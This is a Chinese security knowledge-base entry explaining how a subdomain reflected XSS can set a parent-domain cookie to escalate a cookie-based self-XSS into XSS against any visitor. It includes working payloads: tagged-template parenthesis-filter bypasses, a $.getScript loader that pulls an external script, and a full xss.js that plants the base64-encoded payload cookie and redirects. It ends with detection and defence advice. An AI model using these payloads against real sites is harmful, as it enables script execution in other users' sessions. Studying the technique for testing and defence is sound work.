---
id: web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation
title: Cookie 型 Self-XSS 放大：用同父域子域的反射 XSS 写 domain Cookie（domain=.example.com）再跳转主域页面，把只能打自己的 Self-XSS 变成打任意访客的 XSS
type: scenario
domain: web
path: web/generic/xss
technique: cookie-self-xss-subdomain-domain-cookie-escalation
tags:
- xss
- self-xss
- cookie
- domain-cookie
- subdomain
- reflected-xss
- exploit-chaining
- template-literal
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1344
  verified_at: '2026-12-17T04:10:01+08:00'
  notes: 已对照原文全文核对（原文图片为外部图床链接，未随文下载，无本地图片可看）：alert`document.cookie`、setTimeout`alert\x28document.domain\x29`、$.getScript`//xss.example.com/xss.js`、xss.js 中 vulnerableCookie 的 base64 值/domain=.example.com/跳转 vulnerablePage.html 均与原文一致，base64 编码解码验证正确；已修正一处措辞（“若非括号过滤”→“若括号被过滤”）。未在浏览器复现。
url: /docs/web/generic/xss/web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation/
draft: false
kb_aliases:
- Cookie Based Self-XSS to Good XSS
- cookie 型 self-XSS 放大
- 跨子域 domain cookie 写 payload
- 子域 XSS 覆盖主域 cookie
- $.getScript 加载外部 xss.js
- 标签模板绕过括号过滤
---

## 一句话结论

主域某页面读取 cookie 值、base64 解码后直接拼进 DOM，构成只能打自己的 Cookie 型 Self-XSS；但同一父域下任意子域的 XSS 都可以用 `document.cookie="...;domain=.example.com;path=/"` 给父域设置 cookie。攻击者先借子域反射 XSS（括号被过滤时用 `setTimeout\`alert\x28document.domain\x29\`` 之类标签模板绕过，长度受限时 `$.getScript\`//attacker/xss.js\`` 加载外部脚本）在受害者浏览器种下父域 cookie，再跳转 `https://example.com/vulnerablePage.html`，主域页面把 cookie 解码进 DOM 执行脚本，Self-XSS 即被放大为对所有访问者生效的 XSS。

## 原理

- **Self-XSS 起点**：主域页面 `vulnerablePage.html` 把名为 `vulnerableCookie` 的 cookie 做 base64 解码后映射进 DOM。当 cookie 值为 `--></script><script>alert(document.domain);//` 的 base64 编码时，解码结果闭合原有标记并注入新 `<script>` 执行。由于浏览器只允许用户给自己设 cookie（没有别的漏洞时），这通常被视为只能打自己的 Self-XSS。
- **跨子域写 cookie**：Cookie 的 `domain=.example.com` 作用域覆盖所有 `*.example.com` 子域；反过来，任意 `*.example.com` 子域上的 JS 都能设置该 domain cookie（“域可以在所有子域上设置有效的 cookie，也可以从子域覆盖主域的 cookie”）。因此子域 XSS 里执行 `document.cookie = "vulnerableCookie=<base64>;path=/;domain=.example.com;"`，浏览器访问 `https://example.com/vulnerablePage.html` 时会带上该 cookie → 主域页面解码后注入 DOM → XSS 以 `example.com` 源执行。
- **子域 XSS 的过滤绕过**：该子域反射点过滤括号 `()`，直接 `alert(document.domain)` 不生效；用 ES6 标签模板（tagged template）调用替代括号：`alert\`document.cookie\`` 只会把模板文本当字符串弹出（看到的是字符串 `document.cookie` 而非值），要真正执行需用 `setTimeout\`alert\x28document.domain\x29\``——模板字面量里的 `\x28`/`\x29` 在字符串层面还原成 `(`/`)`，setTimeout 把该字符串当代码求值。
- **长度受限 → 外部脚本**：payload 还有字符限制，用 jQuery 的 `$.getScript` 标签调用加载攻击者服务器脚本：`$.getScript\`//xss.example.com/xss.js\``。外部 xss.js 把页面换成「Click the button below to continue」按钮，点击后 `setCookieRedir()` 设置父域 cookie 并 `window.location = "https://example.com/vulnerablePage.html"`。
- **Payload cookie 值**：`LS0+PC9zY3JpcHQ+PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pOy8v` = base64(`--></script><script>alert(document.domain);//`)。
- **为什么成立**：低危的子域 XSS 通常被认为“打不到主域”，但 domain cookie 把子域的 JS 执行权延伸到了父域页面所信任的 cookie 输入上；Self-XSS 的“只有自己能设 cookie”前提被同一漏洞赏金范围内的子域 XSS 打破。

## 触发条件

- 主域存在 Cookie 值经解码（如 base64）后进入 DOM/JS 上下文的 Self-XSS 页面。
- 同一父域下存在任意可执行 JS 的子域 XSS（反射/存储皆可）。
- 目标 cookie 不是 HttpOnly 由服务端独占的会话（此场景 cookie 由页面 JS/服务端读取并反射）；攻击者控制的 cookie 可设为 `domain=<父域>; path=/`。
- 受害者可被诱导访问子域 XSS 链接（或社工点击按钮后跳转主域页面）。

## 利用步骤

1. 在主域找到 cookie 值被解码进 DOM 的页面（`https://example.com/vulnerablePage.html`），确认注入点与可闭合内容：cookie 值 base64(`--></script><script>alert(document.domain);//`)。
2. 在同一父域的其它子域找任一反射/存储 XSS，确认能执行 JS。
3. 若括号被过滤，用标签模板 `alert\`document.cookie\`` 验证执行；用 `setTimeout\`alert\x28document.domain\x29\`` 绕过括号过滤真正取值/执行；若长度受限，用 `$.getScript\`//xss.example.com/xss.js\`` 加载外部脚本。
4. xss.js 渲染「Click Me」按钮，点击后执行 `document.cookie = "vulnerableCookie=<base64>;path=/;domain=.example.com;"` 并 `window.location = "https://example.com/vulnerablePage.html"`。
5. 主域页面读取该 cookie、base64 解码并写入 DOM → 脚本在 `example.com` 源执行，Self-XSS 完成放大。

## PoC

```js
// 子域 XSS（页面过滤括号）：标签模板调用替代圆括号
alert`document.cookie`
setTimeout`alert\x28document.domain\x29`
$.getScript`//xss.example.com/xss.js`
```

```js
// https://xss.example.com/xss.js
$('html').html('<h1>Click the button below to continue.</h1><input type="submit" value="Click Me" onclick=setCookieRedir() />');
function setCookieRedir(){
  document.cookie = "vulnerableCookie=LS0+PC9zY3JpcHQ+PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pOy8v;path=/;domain=.example.com;";
  window.location = "https://example.com/vulnerablePage.html";
}
```

```text
base64_decode("LS0+PC9zY3JpcHQ+PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pOy8v")
= --></script><script>alert(document.domain);//
```

## 变体与关联

- 标签模板绕过括号/点号黑名单的完整原语（setTimeout、Function、atob、location 标签调用等）见 [[web-generic-xss-tagged-template-blacklist-bypass]]。
- 其它 Self-XSS 放大路径：[[web-generic-xss-self-xss-csrf-auto-create]]（无 CSRF 的创建接口把 payload 写进受害者账号）、[[web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation]]（OAuth 登录 CSRF）、[[web-generic-xss-self-xss-dashboard-login-csrf-path-cookie-admin-rce]]（登录 CSRF + path cookie）。
- 跨子域 cookie 注入的另一用途：[[web-generic-xss-browser-ntp-cookie-localstorage-privileged-page-takeover]]（子域写 domain cookie 后污染高权限 NTP 页）。
- 关联：[[web-generic-xss-cookie-reflected-redirect-param-two-request]]（cookie 值反射进 JS 的另一形态）。
- 边界：父域在 Public Suffix List 中（如 `foo.co.uk` 的子域不能给 `foo.co.uk` 设 cookie）、cookie 带 `__Host-` 前缀或 HttpOnly 仅服务端使用、主域页面只在特定条件下才反射 cookie 时失效/受影响。

## 检测与防御

- 主域对所有 cookie 输出做上下文编码/转义，不要把 cookie 值当 HTML/JS 渲染（尤其是 base64 解码后的内容）。
- 用 `__Host-` 前缀（禁止 Domain 属性、绑定精确主机）或 host-only cookie 保护关键 cookie，避免任意子域可写；拆分敏感业务到独立注册域。
- 子域与主域同属一个信任边界：任何子域的 XSS 都可能污染父域，子域同样要上 CSP 与输出编码；对 `document.cookie` 中出现 `domain=.` 的合作/第三方脚本做审计。
- 检测：子域反射点出现 `setTimeout\``、`$.getScript\``、`\x28` 等标签模板特征；父域页面下发的 cookie 被 base64 解码出 `</script>`/`<script>` 等标签；`document.cookie` 写入带父域 domain 的可疑脚本。
